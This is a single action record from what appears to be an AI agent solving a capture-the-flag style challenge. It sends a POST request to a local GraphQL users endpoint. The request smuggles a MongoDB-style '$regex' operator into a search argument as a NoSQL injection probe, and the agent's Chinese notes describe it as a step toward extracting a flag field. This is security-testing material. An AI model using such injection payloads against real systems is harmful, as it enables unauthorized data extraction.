# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若 username 命中 admin/admin2 则 regex 通道有效，问题在 flag 字段类型","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \"{\\\\\\\"username\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"^a\\\\\\\"}}\", options: \"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\") { username email } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"regex_username_control","next_movements":[{"content":"对照实验：username $regex ^a 验证 regex 通道在字符串字段上是否有效，据此判定 flag 字段为非字符串类型还是操作符被过滤","id":"probe_domain_endpoint","op":"doing"}]}
```

